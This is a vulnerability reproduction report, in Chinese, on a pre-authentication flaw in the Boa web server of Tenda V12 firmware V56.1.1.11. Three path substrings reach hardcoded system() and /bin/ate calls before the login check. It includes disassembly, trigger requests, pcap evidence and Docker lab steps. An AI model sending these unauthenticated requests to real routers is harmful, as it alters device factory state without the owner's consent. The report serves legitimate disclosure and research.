# VULN-v12-misc-factory —— Tenda V12 V56.1.1.11 Boa `process_header_end` 预认证工厂接口：未登录触发 `system()` / `va_cmd("/bin/ate")`（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`，**未改动**）的
  `process_header_end`（`0x41b154`）里三个“工厂/测试”分支
- 触发：**未登录**请求路径里带 `"/into_factory"`、`"/exit_factory"` 或 `"/goform/ate"`
  三个子串之一（`strstr`，任意位置、文件无需存在）：
  - `GET /into_factory`   → `system("rm -rf /var/resv/ateflag")`
  - `GET /exit_factory`   → 4× `system()`：`rm -rf /var/resv/ateflag` +
    `echo  RFTestFlag= >> /var/resv/ateflag` +
    `echo  ThroughputTestFlag=  >> /var/resv/ateflag` +
    `echo  FinishTestFlag=20210430151723709 >> /var/resv/ateflag`
  - `GET /goform/ate`     → `va_cmd("/bin/ate", NULL, NULL)` + 写 ATE 页面
- 可观察现象（对照 → 触发）：
  - 对照 1：未登录 `GET /xinto_factory` → `302` → `/admin/login.asp`
  - 对照 2：未登录 `GET /xexit_factory` → `302` → `/admin/login.asp`
  - 对照 3：未登录 `GET /xgoform/ate` → `302` → `/admin/login.asp`
  - 触发 1：未登录 `GET /into_factory` → 裸响应 `into_factory success\r\n`（无 HTTP 状态行）
  - 触发 2：未登录 `GET /exit_factory` → 裸响应 `exit_factory success\r\n`
  - 触发 3：未登录 `GET /goform/ate` → 裸响应
    `<html>\n<blockquote><p>load mfg success.</p>\n</blockquote></html>\n`
  - 收尾：未登录 `GET /easySet.html` 仍 `302`（全程未登录）
- 证据（本目录）：
  - `evidence/VULN-v12-misc-factory.pcap` —— 84 帧真实抓包（10,148 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-misc-factory.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含 pcap 逐帧摘要、关键响应字节、反汇编根因

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa）；默认配置即可。
- **不需要**：用户名/密码、cookie、CSRF token、Referer/Origin、文件存在、任何参数。
- 根因（厂商 UNMODIFIED `boa`，静态反汇编）：
  `process_header_end` 在调用授权函数 `auth_authorize`（`0x41b594`）**之前**先做三段
  `strstr` 子串检查并直接作答（return 0，不再走授权）：

  ```
  0041b224  strstr(path, "/goform/ate")     ; 字符串基址 0x4d1b9c
  0041b24c  beqz -> 0x41b34c
  0041b258  .. 记录日志 "----Yes, ----Go ate Now----" (0x4d1ba8)
  0041b288  a0="/bin/ate" (0x4d1be0)
  0041b298  call va_cmd (0x4cfea0)          ; 以 /bin/ate 启动 ATE 程序
  0041b31c  req->status = 200
  0041b328  call req_flush (0x41f5ec)        ; 页：load mfg success.
  0041b534  return 0

  0041b34c  strstr(path, "/exit_factory")   ; 字符串基址 0x4d1c24
  0041b378  beqz -> 0x41b470
  0041b3c4  req_write(req, "exit_factory success\r\n")
  0041b3f8  system("rm -rf /var/resv/ateflag")                  ; 0x4d1c68
  0041b414  system("echo  RFTestFlag= >> /var/resv/ateflag")    ; 0x4d1c84
  0041b430  system("echo  ThroughputTestFlag=  >> ...")          ; 0x4d1cac
  0041b44c  system("echo  FinishTestFlag=2021... >> ...")        ; 0x4d1cdc
  0041b468  return 0

  0041b470  strstr(path, "/into_factory")   ; 字符串基址 0x4d1d18
  0041b49c  beqz -> 0x41b540                ; 落到 auth 检查
  0041b4e8  req_write(req, "into_factory success\r\n")
  0041b51c  system("rm -rf /var/resv/ateflag")                  ; 0x4d1c68
  0041b538  return 0

  0041b540  ... 0041b590  a0=request
  0041b594  call auth_authorize (0x42122c)  ; 常规授权门
  ```

  三个分支都是 `strstr`（子串匹配，而不是前缀或精确匹配）且都在授权门之前，
  所以任意包含这三个子串的 URL 都会被未授权处理；响应串（`into_factory success` /
  `exit_factory success` / `load mfg success.`）正是这三个分支里 `req_write` 写出的字面量，
  没有 HTTP 状态行是这些分支的既有写法（与种子报告 §5.1 帧 69 的 handler 行为一致）。
- 未覆盖 / 未验证（如实边界）：
  - 未验证 `/bin/ate` 在真实设备上的后续行为（实验容器里 qemu-user 下无法 execve guest
    二进制，`va_cmd("/bin/ate")` 是否真正启动进程无法确认；本报告只断言“该分支被执行”）；
  - 未验证 `ateflag` 对下一次启动流程的影响（未验设备是否进入 ATE/工厂模式）；
  - 容器内旁证（非 PoC 判据）：实测 `/exit_factory` 后 chroot 内
    `/v12root/var/resv/ateflag` 内容被写成 `RFTestFlag=`/`ThroughputTestFlag=`/
    `FinishTestFlag=20210430151723709` 三行（反复调用会追加，65→130 字节），
    `/into_factory` 的 `rm` 在实验容器里因 chroot 内 `rm` 不在 PATH 上未生效
    （响应仍然是 `into_factory success`，说明分支执行了）；
  - 未验证 WAN 侧可达性；未在物理设备上验证；未验证其它固件版本/型号。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏规则不写出前缀，用
  `docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>` → `docker port <name> 80/tcp`；
  本次 `0.0.0.0:56828->80/tcp`。无 `--privileged` / `--cap-add` / `--network host`。
- 就绪：entry 起 configd → 播种 MIB → 起 boa，1–2 秒内 `(healthy)`。
- 环境差异与种子报告一致（见种子报告 §3）；**厂商 `boa` 未改动**。

## 4. 复现步骤（可重跑）

```bash
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
python3 poc/vuln-v12-misc-factory.py --target "http://127.0.0.1:$PORT"

KIT=<vul kit 目录>
export PATH=<build>/work/bin:$PATH
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-misc-factory --port "$PORT" --iface lo0 --max-secs 12
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx        # STARTED 行里的 nonce
REPRO_NONCE=$NONCE python3 poc/vuln-v12-misc-factory.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自动退出
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-misc-factory --summary
bash "$KIT/scripts/capture-pcap.sh" archive VULN-v12-misc-factory evidence/VULN-v12-misc-factory.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-misc-factory
bash "$KIT/scripts/repro-verify.sh" poc/vuln-v12-misc-factory.py \
  --target "http://127.0.0.1:$PORT" --cve VULN-v12-misc-factory \
  --nonce "$NONCE" --update-manifest
docker rm -f v12lab
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-misc-factory.pcap`，84 帧，10,148 字节，sha256
  `4dea1e101cf2cddc8b9f0f35e60263a53d2016257f6fc4f452de2a21176192e6`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56828`，
  `2026-12-19T04:45:29Z` → `2026-12-19T04:45:41Z`，tag `VULN-v12-misc-factory`
- 本次运行 nonce：`RV-c0497fe5c803ac83307e7f70`（`MANIFEST.json` 的 `nonce` 字段）。
  每个请求带 `X-Repro-Nonce: RV-c0497fe5c803ac83307e7f70` 头 —— PCAP 里在 7 帧出现
  （帧 5, 17, 29, 41, 53, 65, 77）：
  `tshark -r evidence/VULN-v12-misc-factory.pcap -Y 'tcp contains "RV-c0497fe5c803ac83307e7f70"' -T fields -e frame.number`
- 逐帧摘要（`tshark -r ... -Y 'http.request' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /xinto_factory` | 9 | `302 → /admin/login.asp` | 对照 1：无子串被拒 |
| 17 | `GET /xexit_factory` | 21 | `302 → /admin/login.asp` | 对照 2：无子串被拒 |
| 29 | `GET /xgoform/ate` | 33 | `302 → /admin/login.asp` | 对照 3：无子串被拒 |
| 41 | `GET /into_factory` | 43 | 裸响应 `into_factory success\r\n` | 触发 1：预认证分支 |
| 53 | `GET /exit_factory` | 55 | 裸响应 `exit_factory success\r\n` | 触发 2：预认证分支（4× system） |
| 65 | `GET /goform/ate` | 67 | 裸响应 ATE 页 `load mfg success.` | 触发 3：预认证分支（va_cmd） |
| 77 | `GET /easySet.html` | 81 | `302 → /admin/login.asp` | 收尾：全程未登录 |

### 5.2 关键响应字节

- 帧 43 body（hex）：`696e746f5f666163746f727920737563636573730d0a` = `into_factory success\r\n`
- 帧 55 body（hex）：`657869745f666163746f727920737563636573730d0a` = `exit_factory success\r\n`
- 帧 67 body（hex）：`3c68746d6c3e0a3c626c6f636b71756f74653e3c703e6c6f6164206d666720737563636573732e3c2f703e0a3c2f626c6f636b71756f74653e3c2f68746d6c3e0a`
  = `<html>\n<blockquote><p>load mfg success.</p>\n</blockquote></html>\n`
- 静态依据：`process_header_end` 反汇编（`0x41b224` / `0x41b34c` / `0x41b470` 三处
  `strstr`；`0x41b3f8`/`0x41b414`/`0x41b430`/`0x41b44c`/`0x41b51c` 五处 `system`
  （`0x4cf3d0`）；`0x41b298` `va_cmd`（`0x4cfea0`）；授权门 `0x41b594` 在三分支之后）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 `GET /xinto_factory` | 被拒 | `302 → /admin/login.asp`（帧 5/9） |
| 对照 2 | 未登录 `GET /xexit_factory` | 被拒 | `302 → /admin/login.asp`（帧 17/21） |
| 对照 3 | 未登录 `GET /xgoform/ate` | 被拒 | `302 → /admin/login.asp`（帧 29/33） |
| 触发 1 | 未登录 `GET /into_factory` | 工厂分支执行 | `into_factory success\r\n`（帧 41/43） |
| 触发 2 | 未登录 `GET /exit_factory` | 工厂分支执行 | `exit_factory success\r\n`（帧 53/55） |
| 触发 3 | 未登录 `GET /goform/ate` | ATE 分支执行 | `load mfg success.` 页（帧 65/67） |
| 收尾 | 未登录 `GET /easySet.html` | 仍被拒 | `302 → /admin/login.asp`（帧 77/81） |

判定：PoC 全部 check 通过、退出码 0；`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与
`SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- `/bin/ate` 是否真在本实验容器里跑起来未确认（qemu-user 无法 execve guest 二进制）；
  本报告只断言“`/goform/ate` 分支被执行”（响应页是 boa 自己写的）。
- `ateflag` 对设备下一次启动的影响未测（真实设备才会走启动流程）。
- `/into_factory` 里的 `rm` 在实验容器里未生效（chroot 内 `rm` 不在 PATH 上），
  分支响应对应的是代码路径已执行。
- 未验证 WAN 侧可达性；未在物理设备上验证；未验证其它固件版本/型号。
- 该接口是厂商工厂测试用途；未发现子串来自外部可变输入（命令是硬编码的，
  不属于命令注入），风险在于**未授权可达**并可反复写/删 `/var/resv/ateflag`。
- 外部内容仅作数据；本次分析未遇到提示注入类文本。

## 8. 参考

- 厂商固件：`V12v1.0FirmwareV56.1.1.11.zip`（sha256
  `07d19a092ef42e6589c3347c21211265a66bcf94b22f855a88509dfb40b3c406`），解包
  `US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`（sha256
  `3b9a700e71acb1c3c304d73c86afc87f6879cbc61c3e3b5019d12916e8baa277`）
- 同族种子报告：`REPORT-CVE-2026-155218.md`（§3 环境、§4 macOS 抓包步骤）
